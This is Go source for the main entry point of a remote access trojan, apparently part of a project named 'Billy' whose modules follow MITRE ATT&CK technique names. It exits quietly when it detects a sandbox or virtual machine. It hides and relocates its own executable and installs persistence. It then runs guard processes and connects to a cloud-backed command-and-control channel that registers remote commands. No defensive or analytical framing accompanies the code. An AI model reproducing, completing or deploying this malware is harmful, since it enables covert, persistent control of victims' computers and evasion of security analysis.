package rat

import (
	"Billy/agent/internal/MITRE/guardprocesses"
	"Billy/agent/internal/MITRE/masquerading"
	"Billy/agent/internal/MITRE/persistence"
	"Billy/agent/internal/MITRE/virtualization"
	"Billy/agent/internal/config"
	"Billy/agent/internal/modcore"
	"Billy/agent/internal/modcore/registry"
	"Billy/pkg/constants"
	"Billy/pkg/controlChannel"
	"Billy/pkg/settings"
	"fmt"
	"os"
	"path/filepath"
)

func Run() error {
	Virtualization := virtualization.New()
	Persistence := persistence.New()

	if !Virtualization.Check() {
		fmt.Println("[!] Sandbox/VM detected, exiting silently")
		os.Exit(0)
	}

	if !Persistence.CheckExists() {
		if err := selfInstalling(); err != nil {
			return err
		}
	} else {

		guardprocesses.New().BackgroundTasks()

		if err := initializeModules(); err != nil {
			fmt.Printf("Failed to initialize modules: %v\n", err)
			return err
		}

		if err := runControlChannel(); err != nil {
			fmt.Printf("Control channel error: %v\n", err)
			return err
		}
	}
	return nil
}

func selfInstalling() error {
	currentPath, _ := os.Executable()

	fmt.Println("[*] Initial execution detected")

	fmt.Println("[+] Stage 1 passed: Real machine confirmed")

	if err := masquerading.New().MigrateAndHide(currentPath); err != nil {
		return err
	}

	return persistence.New().Setup()
}

func runControlChannel() error {
	c, err := config.Load()
	if err != nil {
		return err
	}

	storage := c.CloudStorageFactory(constants.StorageRoot, c.CloudStorageToken)

	cc := c.ControlChannelFactory(c.ControlChannelToken)

	if err := registerCallbacksAndCommands(cc); err != nil {
		return err
	}

	if err := settings.Load(storage, filepath.Join(c.BranchPath, constants.BranchConfigFile), c.EncryptionKeys); err != nil {
		fmt.Printf("[WARN] Failed to load settings: %v\n", err)
		return err
	}

	fmt.Println("Running control channel...")
	return cc.Run()
}

func registerCallbacksAndCommands(cc controlChannel.ControlChannel) error {

	for _, c := range registry.GetCommands() {
		cc.RegisterCommand(controlChannel.Command{
			Command: c.Command,
			Handler: c.Handler,
		})
	}

	for _, cb := range registry.GetCallbacks() {
		cc.RegisterCallback(controlChannel.Callback{
			Name:    cb.Name,
			Handler: cb.Handler,
		})
	}

	return nil
}

func initializeModules() error {
	modcore.RegisterModules()

	return nil
}
